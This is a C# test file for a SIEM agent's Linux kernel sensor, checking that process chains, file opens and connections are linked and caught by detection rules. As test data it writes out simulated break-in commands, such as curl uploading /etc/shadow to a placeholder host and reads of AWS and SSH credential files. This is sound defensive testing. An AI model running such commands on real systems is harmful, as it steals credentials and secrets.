// Copyright (c) 2026 TUM Trust Security. All rights reserved.
// Copyright (c) 2026 Pasit Boonpanase and Patchanon Wongtangton. All rights reserved.
// Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0-or-later). See LICENSE in the project root for license information.

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using Tum.Siem.Agent.Models;
using Tum.Siem.Agent.Security;
using Tum.Siem.Agent.Services;
using Tum.Siem.Domain.Entities.Detection;
using Tum.Siem.Infrastructure.Detection;
using Tum.Trust.Security.Core.Models.Logging;
using Tum.Trust.Security.Infrastructure.Sigma;
using Xunit;

namespace Tum.Trust.Security.Tests;

/// <summary>The agent's Linux kernel sensor, from the probe's lines to the server's rules and process tree.</summary>
public sealed class KernelSensorTests : IDisposable
{
    private const int Self = 4000;
    private readonly string _proc = Directory.CreateTempSubdirectory("tum-proc-").FullName;
    private readonly Dictionary<string, string> _links = new(StringComparer.Ordinal);
    private DateTimeOffset _now = new(2027, 1, 1, 3, 0, 0, TimeSpan.Zero);

    public KernelSensorTests()
        => File.WriteAllText(Path.Combine(_proc, "uptime"), "259200.70 1000.00\n");

    public void Dispose() => Directory.Delete(_proc, recursive: true);

    /// <param name="ticking">The clock runs on, as the order of an opened file and a connection needs; otherwise it stands still.</param>
    private KernelSensor Sensor(int maxPerSecond = 1000, bool ticking = false)
    {
        long start = Stopwatch.GetTimestamp();
        return new(maxPerSecond, _proc, path => _links.GetValueOrDefault(path), () => ticking ? _now + Stopwatch.GetElapsedTime(start) : _now, Self);
    }

    /// <summary>A process that is running now, started this long ago.</summary>
    private void Running(int pid, int ppid, string name, string exe, double startedSecondsAgo = 86_400)
    {
        string dir = Path.Combine(_proc, pid.ToString(CultureInfo.InvariantCulture));
        Directory.CreateDirectory(dir);
        string zeros = string.Join(' ', Enumerable.Repeat("0", 17));
        File.WriteAllText(Path.Combine(dir, "stat"), $"{pid} ({name}) S {ppid} {zeros} {(long)Math.Round((259200.70 - startedSecondsAgo) * 100)} 0 0\n");
        _links[$"{_proc}/{pid}/exe"] = exe;
    }

    private static long Ago(int milliseconds) => (long)Stopwatch.GetElapsedTime(0).TotalNanoseconds - milliseconds * 1_000_000L;

    private static void Exec(KernelSensor sensor, int agoMs, int pid, int ppid, string parentName, string file, params string[] args)
    {
        sensor.HandleLine($"E\t{Ago(agoMs)}\t{pid}\t{ppid}\t33\t{parentName}\\x00\\x00\t{file}");
        sensor.HandleLine($"A\t{pid}\t{string.Join("\\x00", args)}\\x00");
    }

    /// <summary>A kernel's type description (BTF) with made-up offsets, laid out as in Linux 6.8: a field may lie in a nameless part.</summary>
    private static byte[] Btf()
    {
        var types = new List<byte>();
        var strings = new List<byte> { 0 };
        int number = 0;
        uint Text(string text)
        {
            int at = strings.Count;
            strings.AddRange([.. Encoding.ASCII.GetBytes(text), 0]);
            return text.Length == 0 ? 0 : (uint)at;
        }

        void Add(params uint[] words) => types.AddRange(words.SelectMany(BitConverter.GetBytes));
        uint Type(string name, uint kind, uint last, params uint[] more)
        {
            Add([Text(name), kind << 24, last, .. more]);
            return (uint)++number;
        }

        uint Structure(string name, uint kind, bool bitfields, params (string Name, uint Type, uint Offset)[] fields)
        {
            Add(Text(name), (bitfields ? 1u << 31 : 0) | kind << 24 | (uint)fields.Length, 4096);
            foreach ((string field, uint type, uint offset) in fields)
            {
                Add(Text(field), type, offset * 8 | (bitfields ? 8u << 24 : 0));
            }

            return (uint)++number;
        }

        uint integer = Type("int", 1, 4, 32);
        Type("a_list", 3, 0, integer, integer, 4);
        Add(Text("big"), 19u << 24 | 1, 8, Text("ONE"), 1, 0);   // a 64-bit enumeration: what bpftrace 0.14 cannot read
        number++;
        Structure("task_struct", 4, false, ("other", integer, 0));   // another one of the same name
        Structure("task_struct", 4, true, ("mm", integer, 2264), ("tgid", integer, 2396), ("real_parent", integer, 2408), ("comm", integer, 2936));
        uint nameless = Structure("", 4, false, ("exe_file", integer, 1100), ("arg_start", integer, 300), ("arg_end", integer, 308));
        Structure("mm_struct", 4, false, ("", nameless, 64));
        uint path = Structure("path", 4, false, ("mnt", integer, 0), ("dentry", integer, 8));
        uint constant = Type("", 10, path);
        Structure("file", 4, false, ("f_path", constant, 152));
        uint either = Structure("", 5, false, ("hash_len", integer, 0));
        uint qstr = Structure("qstr", 4, false, ("", either, 0), ("name", integer, 8));
        Structure("dentry", 4, false, ("d_name", qstr, 32));
        uint[] header = [0x0001EB9F, 24, 0, (uint)types.Count, (uint)types.Count, (uint)strings.Count];
        return [.. header.SelectMany(BitConverter.GetBytes), .. types, .. strings];
    }

    [Fact]
    public void The_Script_For_An_Older_Bpftrace_Gets_The_Places_Of_The_Fields_From_The_Kernel()
    {
        string script = KernelSensor.OlderScript(new KernelTypes(Btf()));
        foreach (string place in new[] { "(uint64)curtask + 2408)", "$p + 2396)", "$p + 2936,", "(uint64)curtask + 2264)", "$mm + 1164) + 160)", "$mm + 364)", "$mm + 372)", "$dentry + 40)" })
        {
            Assert.Contains(place, script, StringComparison.Ordinal);
        }

        // What bpftrace 0.14 does not know; and the lines are those that HandleLine reads.
        Assert.DoesNotContain("BEGIN", script, StringComparison.Ordinal);
        Assert.DoesNotContain("struct ", script, StringComparison.Ordinal);
        foreach (string line in new[] { "ready\\n", "F\\t%llu\\t%d\\t%d\\n", "E\\t%llu\\t%d\\t%d\\t%d\\t%r\\t%s\\n", "X\\t%d\\t%llu\\t%s\\n", "A\\t%d\\t%r\\n", "C\\t%llu\\t%d\\t%d\\t%s\\n" })
        {
            Assert.Contains($"printf(\"{line}\"", script, StringComparison.Ordinal);
            Assert.Contains($"printf(\"{line}\"", KernelSensor.Script, StringComparison.Ordinal);
        }
    }

    [Fact]
    public void A_Kernel_That_Describes_Its_Types_Differently_Is_Refused_With_A_Reason()
    {
        byte[] good = Btf();
        Assert.Contains("task_struct.no_such_field", Assert.Throws<InvalidDataException>(() => new KernelTypes(good).Offset("task_struct", "no_such_field")).Message, StringComparison.Ordinal);
        Assert.Throws<InvalidDataException>(() => new KernelTypes([]));
        Assert.Throws<InvalidDataException>(() => new KernelTypes(new byte[64]));
        Assert.Throws<InvalidDataException>(() => new KernelTypes(good[..60]));
    }

    private List<AgentEventDto> All(KernelSensor sensor) => sensor.Drain(DateTimeOffset.MaxValue);

    private static async Task<List<TumLogEntry>> OnServer(IEnumerable<AgentEventDto> events)
    {
        var entries = new List<TumLogEntry>();
        foreach (AgentEventDto e in events)
        {
            TumLogEntry entry = Assert.Single(await AgentLogLineDecodingTests.IngestEvent(e.EventName, e.Message, e.SourcePath));
            entry.TimestampUtc = e.TimestampUtc;
            entry.PayloadSanitized = System.Text.RegularExpressions.Regex.Replace(entry.PayloadSanitized, "agentId=\\S+", "agentId=agt-1");
            entries.Add(entry);
        }

        return entries;
    }

    [Fact]
    public async Task A_Shell_Under_A_Web_Server_Reaches_The_Critical_Rule_With_Its_Fields()
    {
        Running(900, 1, "nginx", "/usr/sbin/nginx (deleted)");   // the package was updated while it ran
        Running(950, 900, "sh", "/usr/bin/dash", 0.05);
        using KernelSensor sensor = Sensor();
        Exec(sensor, 50, 950, 900, "nginx", "/bin/sh", "sh", "-c", "id; echo \"x\"\\x0apid=1");

        List<TumLogEntry> entries = await OnServer(All(sensor));
        TumLogEntry start = Assert.Single(entries, e => e.EventName == "PROCESS.START");

        Assert.Equal("/usr/bin/dash", TumLogAttributes.Get(start, "Image"));
        Assert.Equal("/usr/sbin/nginx", TumLogAttributes.Get(start, "ParentImage"));
        Assert.Equal("sh -c id; echo 'x';pid=1", TumLogAttributes.Get(start, "CommandLine"));
        Assert.Equal("950", TumLogAttributes.Get(start, "ProcessId"));   // not the pid written in the command
        Assert.Equal("900", TumLogAttributes.Get(start, "ParentProcessId"));
        Assert.Equal("process_creation", TumLogAttributes.Get(start, TumLogAttributes.LogSourceCategory));
        Assert.Equal("linux", TumLogAttributes.Get(start, TumLogAttributes.LogSourceProduct));

        var engine = new SigmaRuleEngine();
        engine.RegisterRule(SigmaRuleParser.ParseYaml(File.ReadAllText(RepoFile("rules", "web_post_exploit", "web_proc_shell_spawn.yml"))));
        Assert.NotEmpty(engine.Evaluate(start));
    }

    /// <param name="delayMs">How late the probe's lines are read. The times in them are the kernel's and do not move.</param>
    [Theory]
    [InlineData(0, 0)]
    [InlineData(1500, 0)]
    [InlineData(0, 5)]   // a busy computer: the agent heard of the open 5 ms after the connection was made
    public async Task A_Break_In_Is_One_Chain_Although_The_Services_Started_Before_The_Agent_And_Sources_Arrive_Out_Of_Order(int delayMs, int heardLateMs)
    {
        Running(900, 1, "php-fpm8.2", "/usr/sbin/php-fpm8.2");
        Running(901, 900, "php-fpm8.2", "/usr/sbin/php-fpm8.2");   // a forked worker: it never started a program
        Running(950, 901, "sh", "/usr/bin/dash", 0.1);
        Running(951, 950, "curl", "/usr/bin/curl", 0.06);
        using KernelSensor sensor = Sensor(ticking: true);

        Fork(sensor, 0, 1, 2);   // any earlier line: the sensor learns from it how the kernel's clock runs
        long opened = Ago(0);
        sensor.HandleFileOpen(950, "/home/app/.aws/credentials");   // now; the probe's older lines come after it
        await Task.Delay(delayMs);
        sensor.HandleLine($"E\t{opened - 100_000_000}\t950\t901\t33\tphp-fpm8.2\\x00\t/bin/sh");
        sensor.HandleLine("A\t950\tsh\\x00");
        sensor.HandleLine($"E\t{opened - 60_000_000}\t951\t950\t33\tsh\\x00\t/usr/bin/curl");
        sensor.HandleLine("A\t951\tcurl\\x00https://example.org\\x00");
        sensor.HandleLine($"C\t{(heardLateMs == 0 ? Ago(0) : opened - (heardLateMs * 1_000_000L))}\t951\t443\t203.0.113.9");

        List<AgentEventDto> events = All(sensor);
        Assert.Equal(events.OrderBy(e => e.TimestampUtc), events);

        var tracker = new ProcessLineageTracker(new Clock(_now.AddMinutes(1)));
        BehavioralFinding finding = Assert.Single((await OnServer(events)).Select(tracker.Observe), f => f is not null)!;
        Assert.Equal("php-fpm", finding.Features["service"]);
        Assert.Contains(".aws/credentials", finding.Features["credentialPath"], StringComparison.Ordinal);
        Assert.Equal("203.0.113.9:443 (203.0.113.9)", finding.Features["destination"]);
    }

    /// <summary>A wrapper that has run for days under a service is not part of a break-in that happens now.</summary>
    [Fact]
    public async Task A_Process_That_Ran_Long_Before_Is_Not_A_Fresh_Link()
    {
        Running(900, 1, "java", "/usr/bin/java");
        Running(910, 900, "wrapper", "/opt/app/wrapper", startedSecondsAgo: 80_000);
        Running(950, 910, "sh", "/usr/bin/dash", 0.05);
        using KernelSensor sensor = Sensor(ticking: true);
        Exec(sensor, 50, 950, 910, "wrapper", "/bin/sh", "sh", "-c", "cat /etc/shadow");
        sensor.HandleLine($"C\t{Ago(0)}\t950\t443\t203.0.113.9");

        var tracker = new ProcessLineageTracker(new Clock(_now.AddMinutes(1)));
        Assert.All((await OnServer(All(sensor))).Select(tracker.Observe), Assert.Null);
    }

    private static void Fork(KernelSensor sensor, int agoMs, int maker, int pid) => sensor.HandleLine($"F\t{Ago(agoMs)}\t{maker}\t{pid}");

    private async Task<List<BehavioralFinding>> Findings(KernelSensor sensor)
    {
        var tracker = new ProcessLineageTracker(new Clock(_now.AddMinutes(1)));
        return (await OnServer(All(sensor))).Select(tracker.Observe).OfType<BehavioralFinding>().ToList();
    }

    /// <summary>sh -c 'curl -d @- host &lt; secret': the process opens the secret first and then becomes curl.</summary>
    [Fact]
    public async Task A_Secret_Opened_Before_The_Process_Becomes_Curl_Is_Not_Forgotten()
    {
        Running(900, 1, "nginx", "/usr/sbin/nginx");
        using KernelSensor sensor = Sensor(ticking: true);
        Fork(sensor, 200, 900, 950);
        Exec(sensor, 190, 950, 900, "nginx", "/bin/sh", "sh");
        Fork(sensor, 100, 950, 951);
        sensor.HandleFileOpen(951, "/home/app/.aws/credentials");
        Exec(sensor, 0, 951, 950, "sh", "/usr/bin/curl", "curl", "-d", "@-", "https://example.org");
        sensor.HandleLine($"C\t{Ago(0)}\t951\t443\t203.0.113.9");

        Assert.Single(await Findings(sensor));
    }

    /// <summary>( curl ... &amp; ) and setsid: the process in the middle has ended, and the kernel now calls init the parent.</summary>
    [Fact]
    public async Task A_Process_In_The_Middle_That_Has_Ended_Does_Not_Break_The_Chain()
    {
        Running(900, 1, "nginx", "/usr/sbin/nginx");
        using KernelSensor sensor = Sensor(ticking: true);
        Fork(sensor, 200, 900, 950);
        Exec(sensor, 190, 950, 900, "nginx", "/bin/sh", "sh");
        Fork(sensor, 150, 950, 951);
        Fork(sensor, 140, 951, 952);
        Exec(sensor, 100, 952, 1, "systemd", "/usr/bin/curl", "curl", "-T", "/etc/shadow", "https://example.org");
        sensor.HandleLine($"C\t{Ago(0)}\t952\t443\t203.0.113.9");

        Assert.Equal("nginx", Assert.Single(await Findings(sensor)).Features["service"]);
    }

    /// <summary>Any process can name itself "java"; that must not cut it off from the real service above it.</summary>
    [Fact]
    public async Task A_Process_Cannot_Leave_The_Chain_By_Naming_Itself_As_A_Service()
    {
        Running(900, 1, "nginx", "/usr/sbin/nginx");
        Running(950, 900, "java", "/usr/bin/python3.11", 0.1);
        Running(951, 950, "curl", "/usr/bin/curl", 0.06);
        using KernelSensor sensor = Sensor(ticking: true);
        Exec(sensor, 100, 950, 900, "nginx", "/usr/bin/python3", "python3", "x.py");
        sensor.HandleFileOpen(950, "/etc/shadow");
        Exec(sensor, 0, 951, 950, "java", "/usr/bin/curl", "curl", "https://example.org");
        sensor.HandleLine($"C\t{Ago(0)}\t951\t443\t203.0.113.9");

        Assert.Equal("nginx", Assert.Single(await Findings(sensor)).Features["service"]);
    }

    /// <summary>dash replaces itself with the last command of "sh -c id", so /proc may already show id for the shell's start.</summary>
    [Fact]
    public void The_Program_Is_The_One_That_Started_Not_The_One_That_Runs_By_Now()
    {
        Running(950, 900, "id", "/usr/bin/id", 0.1);
        using KernelSensor sensor = Sensor();
        sensor.HandleLine($"E\t{Ago(20)}\t950\t900\t33\tphp-fpm8.2\t/tmp/harmless");
        sensor.HandleLine("X\t950\t9\tbash");
        sensor.HandleLine("A\t950\tsh\\x00-c\\x00id\\x00");

        AgentEventDto start = Assert.Single(All(sensor), e => e.EventName == KernelSensor.ProcessStart);
        Assert.Matches(" exe=\"(/[a-z/]+/)?bash\" ", start.Message);
    }

    /// <summary>bpftrace 0.23 gives no file name: the path comes from the arguments, if the kernel names the same program.</summary>
    [Theory]
    [InlineData("/tmp/evil", "evil", "/tmp/evil")]
    [InlineData("/usr/sbin/cron", "evil", "evil")]
    public void Without_A_File_Name_The_Path_Comes_From_The_Arguments(string typed, string kernelName, string expected)
    {
        using KernelSensor sensor = Sensor();
        sensor.HandleLine($"E\t{Ago(20)}\t950\t900\t33\tsh\t");
        sensor.HandleLine($"X\t950\t9\t{kernelName}");
        sensor.HandleLine($"A\t950\t{typed}\\x00");
        Assert.Contains($" exe=\"{expected}\" ", Assert.Single(All(sensor)).Message, StringComparison.Ordinal);
    }

    /// <summary>"cat file" has ended when its open is handled; its start is read a moment later.</summary>
    [Fact]
    public void The_Reader_Of_A_Secret_Is_Named_Even_When_It_Has_Ended()
    {
        using KernelSensor sensor = Sensor();
        sensor.HandleFileOpen(950, "/home/app/.aws/credentials");
        Exec(sensor, 0, 950, 900, "sh", "/usr/bin/cat", "cat", "credentials");
        Assert.Contains(" exe=\"/usr/bin/cat\" ", Assert.Single(All(sensor), e => e.EventName == KernelSensor.FileOpen).Message, StringComparison.Ordinal);
    }

    [Fact]
    public void A_Cut_Command_Says_So_And_Hex_Typed_By_Someone_Stays_As_Typed()
    {
        using KernelSensor sensor = Sensor();
        sensor.HandleLine($"E\t{Ago(20)}\t950\t900\t33\tsh\t/bin/sh");
        sensor.HandleLine("X\t950\t5000\tdash");
        sensor.HandleLine(@"A	950	sh\x00-c\x00printf '\x63\x75'".Replace(@"\t", "\t", StringComparison.Ordinal));

        string message = Assert.Single(All(sensor)).Message;
        Assert.Contains(@"cmd=""sh -c printf '\x63\x75' …"" cmd_cut=true", message, StringComparison.Ordinal);
    }

    /// <summary>A loop in a script must not hide a secret that is opened or a shell that a service starts.</summary>
    [Fact]
    public void A_Flood_Of_Starts_By_A_Shell_Leaves_Room_For_The_Rest_And_What_Was_Dropped_Is_Tried_Again()
    {
        using KernelSensor sensor = Sensor(maxPerSecond: 10);
        for (int i = 0; i < 50; i++)
        {
            Exec(sensor, 20, 1000 + i, 76, "sh", "/usr/bin/true", "true");
        }

        Exec(sensor, 20, 77, 900, "nginx", "/bin/sh", "sh");
        sensor.HandleFileOpen(77, "/etc/shadow");
        List<AgentEventDto> events = All(sensor);
        Assert.Contains(events, e => e.EventName == KernelSensor.FileOpen);
        Assert.Contains(events, e => e.Message.Contains("parent_exe=\"nginx\"", StringComparison.Ordinal));

        for (int i = 0; i < 12; i++)
        {
            sensor.HandleFileOpen(200 + i, "/etc/shadow");
        }

        sensor.HandleFileOpen(300, "/srv/db.env", decoy: true);
        Assert.Contains(sensor.Drain(DateTimeOffset.MaxValue), e => e.EventName == KernelSensor.DecoyOpen);
        sensor.HandleFileOpen(211, "/etc/shadow");

        Assert.DoesNotContain(All(sensor), e => e.Message.Contains("pid=211 ", StringComparison.Ordinal));
        _now = _now.AddSeconds(1);
        sensor.HandleFileOpen(211, "/etc/shadow");
        Assert.Contains(All(sensor), e => e.Message.Contains("pid=211 ", StringComparison.Ordinal));
    }

    /// <summary>Perl opens /etc/shadow for every account lookup of root, so the event names the script.</summary>
    [Theory]
    [InlineData(" script=\"/usr/sbin/adduser\"", "-wT", "/usr/sbin/adduser", "x")]
    [InlineData(" script=\"/usr/sbin/needrestart\"", "/usr/sbin/needrestart")]
    [InlineData("", "-e", "getpwnam('root')", "/usr/sbin/adduser")]
    [InlineData("", "-I/tmp", "/usr/sbin/adduser")]
    [InlineData("", "adduser")]
    public void A_File_Opened_By_Perl_Names_The_Script(string script, params string[] args)
    {
        using KernelSensor sensor = Sensor();
        Exec(sensor, 20, 41, 12, "sh", "/usr/bin/perl", ["perl", .. args]);
        sensor.HandleFileOpen(41, "/etc/shadow");
        Exec(sensor, 10, 42, 12, "sh", "/usr/bin/cat", "cat", "/usr/sbin/adduser");
        sensor.HandleFileOpen(42, "/etc/shadow");
        List<string> opens = All(sensor).Where(e => e.EventName == KernelSensor.FileOpen).Select(e => e.Message).ToList();
        Assert.Contains($"pid=41 exe=\"/usr/bin/perl\"{script} path=\"/etc/shadow\"", opens);
        Assert.Contains("pid=42 exe=\"/usr/bin/cat\" path=\"/etc/shadow\"", opens);
    }

    /// <summary>Package installations look up accounts with perl. Only the scripts of the system and the exact text of man-db are theirs.</summary>
    [Theory]
    [InlineData("/usr/bin/perl", "perl\0-e\0@pwd = getpwnam(\"man\"); $) = $( = $pwd[3]; $> = $< = $pwd[2];\n\t     exec \"/usr/bin/mandb\", @ARGV\0--\0-pq\0", " script=\"/var/lib/dpkg/info/man-db.postinst\"", false)]
    [InlineData("/usr/bin/perl", "perl\0-e\0@pwd = getpwnam(\"man\"); $) = $( = $pwd[3]; $> = $< = $pwd[2];\n\t     exec \"/usr/bin/mandb\", @ARGV; print getspnam('root')\0--\0-pq\0", "", true)]
    [InlineData("/usr/bin/perl", "perl\0-Mevil\0-e\0@pwd = getpwnam(\"man\"); $) = $( = $pwd[3]; $> = $< = $pwd[2];\n\t     exec \"/usr/bin/mandb\", @ARGV\0--\0-pq\0", "", true)]
    [InlineData("/usr/bin/perl", "adduser\0", " script=\"/usr/sbin/adduser\"", false)]   // measured on Ubuntu 22.04 and 24.04
    [InlineData("/usr/bin/perl", "adduser\0\0\0", " script=\"/usr/sbin/adduser\"", false)]
    [InlineData("/usr/bin/perl", "adduser\0-e\0getspnam('root')\0", "", true)]
    [InlineData("/usr/bin/perl", "evil\0", "", true)]
    [InlineData("/usr/bin/python3", "adduser\0", "", true)]
    [InlineData("/usr/bin/perl", null, "", true)]
    [InlineData("/usr/bin/perl", "perl\0-w\0/usr/share/debconf/frontend\0", " script=\"/usr/share/debconf/frontend\"", false)]
    [InlineData("/usr/bin/perl", "perl\0-e\0getspnam('root')\0", "", true)]
    [InlineData("/usr/bin/cat", null, "", true)]
    [InlineData("/usr/sbin/sshd", null, "", false)]
    public async Task A_Package_Installation_Is_Not_Called_A_Thief(string exe, string? commandLine, string added, bool alert)
    {
        using KernelSensor sensor = Sensor();
        Running(60, 1, "x", exe);
        if (commandLine != null)
        {
            File.WriteAllText(Path.Combine(_proc, "60", "cmdline"), commandLine);
        }

        sensor.HandleFileOpen(60, "/etc/shadow");
        AgentEventDto open = Assert.Single(All(sensor), e => e.EventName == KernelSensor.FileOpen);
        Assert.Equal($"pid=60 exe=\"{exe}\"{added} path=\"/etc/shadow\"", open.Message);

        var engine = new SigmaRuleEngine();
        engine.RegisterRule(SigmaRuleParser.ParseYaml(File.ReadAllText(RepoFile("rules", "ai_security", "ai_agent_credential_exfiltration.yml"))));
        Assert.Equal(alert ? 1 : 0, engine.Evaluate(Assert.Single(await OnServer([open]))).Count);
    }

    /// <summary>A short program can be gone between the two looks at it: no perl without its script may remain.</summary>
    [Fact]
    public void A_Perl_That_Ends_While_It_Is_Looked_At_Keeps_Its_Script()
    {
        Running(60, 1, "adduser", "/usr/bin/perl");
        string command = Path.Combine(_proc, "60", "cmdline");
        File.WriteAllText(command, "perl\0/usr/sbin/adduser\0--system\0zzdemo\0");
        using KernelSensor sensor = new(1000, _proc, path =>
        {
            File.Delete(command);   // it ends right after its name was read
            return _links.GetValueOrDefault(path);
        }, () => _now, Self);

        sensor.HandleFileOpen(60, "/etc/shadow");
        AgentEventDto open = Assert.Single(All(sensor), e => e.EventName == KernelSensor.FileOpen);
        Assert.Equal("pid=60 exe=\"/usr/bin/perl\" script=\"/usr/sbin/adduser\" path=\"/etc/shadow\"", open.Message);
    }

    /// <summary>Without bpftrace the command is read after the file was opened. By then this perl has become mandb; its parent still runs.</summary>
    [Theory]
    [InlineData("/usr/bin/perl", "/usr/bin/dash", "/bin/sh\0-e\0/var/lib/dpkg/info/man-db.postinst\0triggered\0/usr/share/man\0", "/usr/bin/mandb\0-pq\0", true)]
    [InlineData("/usr/bin/mandb", "/usr/bin/dash", "sh\0/var/lib/dpkg/info/man-db.postinst\0", "/usr/bin/mandb\0-pq\0", true)]
    [InlineData("/usr/bin/mandb", "/usr/bin/dash", "sh\0/var/lib/dpkg/info/man-db.postinst\0", "", true)]
    [InlineData("/usr/bin/mandb", "/usr/bin/dash", "sh\0/home/a/x.sh\0", "", false)]
    [InlineData("/usr/bin/perl", "/usr/bin/dash", "sh\0-c\0perl x\0/var/lib/dpkg/info/man-db.postinst\0", "/usr/bin/mandb\0-pq\0", false)]
    [InlineData("/usr/bin/perl", "/tmp/evil", "sh\0/var/lib/dpkg/info/man-db.postinst\0", "/usr/bin/mandb\0-pq\0", false)]
    [InlineData("/usr/bin/perl", "/usr/bin/dash", "sh\0/var/lib/dpkg/info/man-db.postinst\0", "perl\0-e\0getspnam('root')\0", false)]
    public void A_Perl_That_Became_Mandb_Is_Known_By_Its_Parent(string exe, string parentExe, string parent, string now, bool known)
    {
        using KernelSensor sensor = Sensor();
        Running(50, 1, "sh", parentExe);
        Running(60, 50, "perl", exe);
        File.WriteAllText(Path.Combine(_proc, "50", "cmdline"), parent);
        File.WriteAllText(Path.Combine(_proc, "60", "cmdline"), now);

        sensor.HandleFileOpen(60, "/etc/shadow");
        AgentEventDto open = Assert.Single(All(sensor), e => e.EventName == KernelSensor.FileOpen);
        Assert.Equal(known, open.Message.Contains("exe=\"/usr/bin/perl\" script=\"/var/lib/dpkg/info/man-db.postinst\"", StringComparison.Ordinal));
    }

    /// <summary>Any account can start programs as fast as it likes, from several parents.</summary>
    [Fact]
    public void A_Flood_Of_Starts_By_Other_Programs_Hides_No_Secret_And_No_Decoy()
    {
        using KernelSensor sensor = Sensor(maxPerSecond: 10);
        for (int i = 0; i < 80; i++)
        {
            Exec(sensor, 20, 1000 + i, 70 + (i % 4), "python3", "/usr/bin/true", "true");
        }

        sensor.HandleFileOpen(77, "/home/app/.ssh/id_rsa");
        sensor.HandleFileOpen(78, "/srv/db.env", decoy: true);
        List<AgentEventDto> events = All(sensor);
        Assert.Equal(10, events.Count(e => e.EventName == KernelSensor.ProcessStart));
        Assert.Contains(events, e => e.EventName == KernelSensor.FileOpen);
        Assert.Contains(events, e => e.EventName == KernelSensor.DecoyOpen);
    }

    [Fact]
    public void A_Program_That_Is_Already_Gone_Is_Reported_From_The_Kernels_Own_Data()
    {
        using KernelSensor sensor = Sensor();
        Exec(sensor, 20, 77, 76, "apache2", "/usr/bin/id", "id", "-u");

        AgentEventDto e = Assert.Single(All(sensor));
        Assert.Contains("exe=\"/usr/bin/id\" parent_exe=\"apache2\"", e.Message, StringComparison.Ordinal);
        Assert.Contains("cmd=\"id -u\"", e.Message, StringComparison.Ordinal);
    }

    [Fact]
    public void A_Start_Whose_Arguments_Were_Lost_Is_Still_Reported()
    {
        using KernelSensor sensor = Sensor();
        sensor.HandleLine($"E\t{Ago(1000)}\t77\t76\t0\tsh\t/usr/bin/id");

        Assert.Contains("cmd=\"/usr/bin/id\"", Assert.Single(All(sensor)).Message, StringComparison.Ordinal);
    }

    [Fact]
    public void Repeats_Loopback_And_The_Agents_Own_Work_Are_Left_Out()
    {
        using KernelSensor sensor = Sensor();
        Exec(sensor, 20, 77, Self, "agent", "/usr/bin/journalctl", "journalctl");
        sensor.HandleFileOpen(Self, "/etc/shadow");
        sensor.HandleLine($"C\t{Ago(0)}\t{Self}\t443\t203.0.113.9");
        sensor.HandleLine($"C\t{Ago(0)}\t80\t5432\t127.0.0.1");
        sensor.HandleLine($"C\t{Ago(0)}\t80\t5432\t::1");
        Assert.Empty(All(sensor));

        for (int i = 0; i < 3; i++)
        {
            sensor.HandleLine($"C\t{Ago(0)}\t80\t5432\t::ffff:10.0.0.9");
            sensor.HandleFileOpen(80, "/etc/shadow");
        }

        Assert.Equal(["FILE.OPEN", "NET.CONNECT"], All(sensor).Select(e => e.EventName).Order(StringComparer.Ordinal));
    }

    [Fact]
    public async Task A_Connection_Names_The_Account_And_Says_When_The_Programs_File_Was_Deleted()
    {
        string gone = Path.Combine(_proc, "updater");
        Running(900, 1, "updater", gone + " (deleted)");
        File.WriteAllText(Path.Combine(_proc, "900", "status"), "Name:\tupdater\nUid:\t4294901\t0\t0\t0\nGid:\t33\t33\t33\t33\n");
        string updated = Path.Combine(_proc, "service");
        File.WriteAllText(updated, string.Empty);   // the new version that a package update put in place of the running one
        Running(901, 1, "service", updated + " (deleted)");
        using KernelSensor sensor = Sensor();
        sensor.HandleLine($"C\t{Ago(0)}\t900\t443\t203.0.113.9");
        sensor.HandleLine($"C\t{Ago(0)}\t901\t443\t203.0.113.9");

        List<AgentEventDto> connections = All(sensor).Where(e => e.EventName == "NET.CONNECT").ToList();
        AgentEventDto deleted = Assert.Single(connections, e => e.Message.StartsWith("pid=900 ", StringComparison.Ordinal));
        Assert.Contains("\" user=\"4294901\" exe_deleted=true dst=203.0.113.9:443 ", deleted.Message, StringComparison.Ordinal);
        AgentEventDto replaced = Assert.Single(connections, e => e.Message.StartsWith("pid=901 ", StringComparison.Ordinal));
        Assert.DoesNotContain("exe_deleted", replaced.Message, StringComparison.Ordinal);
        Assert.DoesNotContain("user=", replaced.Message, StringComparison.Ordinal);   // its status could not be read

        TumLogEntry entry = Assert.Single(await OnServer([deleted]));
        Assert.Equal("4294901", TumLogAttributes.Get(entry, "User"));
        Assert.Equal("203.0.113.9", TumLogAttributes.Get(entry, TumLogAttributes.DestinationIp));
    }

    [Fact]
    public void Events_Over_The_Limit_Are_Counted_And_The_Count_Is_Reported()
    {
        using KernelSensor sensor = Sensor(maxPerSecond: 5);
        for (int i = 0; i < 25; i++)
        {
            Exec(sensor, 20, 1000 + i, 76, "sh", "/usr/bin/id", "id");
        }

        List<AgentEventDto> events = All(sensor);
        Assert.Equal(5, events.Count(e => e.EventName == KernelSensor.ProcessStart));
        Assert.Equal("count=20 total=20", Assert.Single(events, e => e.EventName == KernelSensor.EventsLost).Message);
        Assert.Empty(All(sensor));
    }

    [Theory]
    [InlineData("")]
    [InlineData("E\t1\t2")]
    [InlineData("E\tx\t1\t2\t3\tsh\t/bin/sh")]
    [InlineData("A\t5\tabc")]
    [InlineData("C\t1\t2\t99999999999\t203.0.113.9")]
    [InlineData("C\t1\t2\t443\tnot-an-address")]
    [InlineData("C\t1\t2\t70000\t203.0.113.9")]
    public void A_Line_That_Is_Not_Ours_Is_Ignored(string line)
    {
        using KernelSensor sensor = Sensor();
        sensor.HandleLine(line);
        Assert.Empty(All(sensor));
    }

    [Fact]
    public async Task A_Failed_Send_Is_Repeated_With_The_Same_Event_Id()
    {
        using var stop = new CancellationTokenSource(TimeSpan.FromSeconds(30));
        using var sensor = new KernelSensor(proc: _proc, readLink: _ => null, selfPid: Self);
        Exec(sensor, 20, 77, 76, "sh", "/usr/bin/id", "id");
        var ids = new List<string>();

        await sensor.RunAsync(
            (events, _) =>
            {
                ids.AddRange(events.Where(e => e.Message.Contains("pid=77 ", StringComparison.Ordinal)).Select(e => e.EventId));
                if (ids.Count == 2)
                {
                    stop.Cancel();
                }

                return Task.FromResult(ids.Count >= 2);
            },
            stop.Token);

        Assert.Equal(2, ids.Count);
        Assert.Equal(ids[0], ids[1]);
    }

    [Theory]
    [InlineData("mysql -u root -pHunter2 shop", "mysql -u root -p*** shop")]
    [InlineData("mysqldump --password=Hunter2 shop", "mysqldump --password=*** shop")]
    [InlineData("sshpass -p Hunter2 ssh app@db", "sshpass -p *** ssh app@db")]
